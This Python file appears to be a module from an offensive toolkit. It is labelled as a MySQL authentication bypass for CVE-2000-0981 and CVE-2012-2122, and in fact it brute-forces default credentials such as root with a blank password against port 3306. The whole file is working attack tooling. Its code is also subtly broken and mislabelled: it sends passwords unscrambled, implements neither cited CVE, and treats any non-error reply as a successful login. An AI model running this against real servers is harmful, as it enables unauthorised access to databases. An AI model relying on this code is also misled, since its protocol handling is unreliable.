import socket
import struct
import hashlib
from typing import Optional, Dict, Any, List
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class MySQLAuthBypass:
    def __init__(self, logger=None):
        self.name = "MySQL Auth Bypass"
        self.cve = "CVE-2000-0981, CVE-2012-2122"
        self.description = "MySQL authentication bypass and credential testing"
        self.target_os = "Windows/Linux"
        self.ports = [3306]
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        self.default_creds = [
            ('root', ''),
            ('root', 'root'),
            ('root', 'password'),
            ('admin', 'admin'),
            ('mysql', 'mysql'),
        ]
        
    def scan(self, target: str, port: int = 3306, usernames: List[str] = None, passwords: List[str] = None) -> Dict[str, Any]:
        results = {
            "target": target,
            "module": self.name,
            "status": "pending",
            "details": {},
            "credentials_found": []
        }
        
        if not usernames:
            usernames = [c[0] for c in self.default_creds]
        if not passwords:
            passwords = [c[1] for c in self.default_creds]
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((target, port))
            
            greeting = sock.recv(4096)
            
            if not self._is_mysql_server(greeting):
                results["status"] = "failed"
                results["details"]["reason"] = "MySQL service not found"
                sock.close()
                return results
            
            server_info = self._parse_greeting(greeting)
            results["details"]["server_version"] = server_info.get("version")
            results["details"]["protocol_version"] = server_info.get("protocol_version")
            
            if self.logger:
                self.logger.log(f"MySQL server detected: {server_info.get('version')}", LogLevel.SUCCESS, indent=1)
            
            sock.close()
            
            found_creds = self._test_credentials(target, port, usernames, passwords)
            results["credentials_found"] = found_creds
            
            if found_creds:
                results["status"] = "successful"
                results["details"]["authentication_possible"] = True
                results["details"]["credential_count"] = len(found_creds)
                if self.logger:
                    for cred in found_creds:
                        self.logger.log(f"Valid credential: {cred['username']}:{cred['password']}", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "safe"
                results["details"]["reason"] = "No default credentials accepted"
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error scanning MySQL: {e}", LogLevel.ERROR)
        
        return results
    
    def _is_mysql_server(self, greeting: bytes) -> bool:
        try:
            return len(greeting) > 4 and greeting[4:5] == b'\x0a'
        except:
            return False
    
    def _parse_greeting(self, greeting: bytes) -> Dict[str, Any]:
        try:
            protocol_version = greeting[4]
            null_pos = greeting.find(b'\x00', 5)
            if null_pos > 5:
                version = greeting[5:null_pos].decode('utf-8', errors='ignore')
                return {
                    "protocol_version": protocol_version,
                    "version": version
                }
        except:
            pass
        return {"protocol_version": None, "version": "unknown"}
    
    def _test_credentials(self, target: str, port: int, usernames: List[str], passwords: List[str]) -> List[Dict[str, str]]:
        found = []
        
        for username in usernames:
            for password in passwords:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(3)
                    sock.connect((target, port))
                    
                    greeting = sock.recv(4096)
                    
                    auth_packet = self._craft_auth_packet(username, password, greeting)
                    sock.send(auth_packet)
                    
                    response = sock.recv(4096)
                    sock.close()
                    
                    if self._check_auth_success(response):
                        found.append({"username": username, "password": password if password else "(blank)"})
                        if self.logger:
                            self.logger.log(f"[+] MySQL Auth Success: {username}:{password or '(blank)'}", LogLevel.SUCCESS, indent=2)
                
                except:
                    pass
        
        return found
    
    def _craft_auth_packet(self, username: str, password: str, greeting: bytes) -> bytes:
        try:
            thread_id = struct.unpack("<I", greeting[8:12])[0]
            
            client_flags = 0x0201 | 0x0020 | 0x0040 | 0x0800 | 0x1000 | 0x8000
            max_packet = 0x00ffffff
            charset = 33
            
            auth_packet = struct.pack("<I", client_flags)
            auth_packet += struct.pack("<I", max_packet)
            auth_packet += bytes([charset])
            auth_packet += b'\x00' * 23
            auth_packet += username.encode() + b'\x00'
            
            if password:
                auth_packet += bytes([len(password)])
                auth_packet += password.encode()
            else:
                auth_packet += b'\x00'
            
            size = len(auth_packet)
            header = struct.pack("<I", size)[:3]
            packet_num = b'\x01'
            
            return header + packet_num + auth_packet
        except:
            return b''
    
    def _check_auth_success(self, response: bytes) -> bool:
        if len(response) < 5:
            return False
        return response[4] != 0xff
    
auxiliary_module = MySQLAuthBypass()
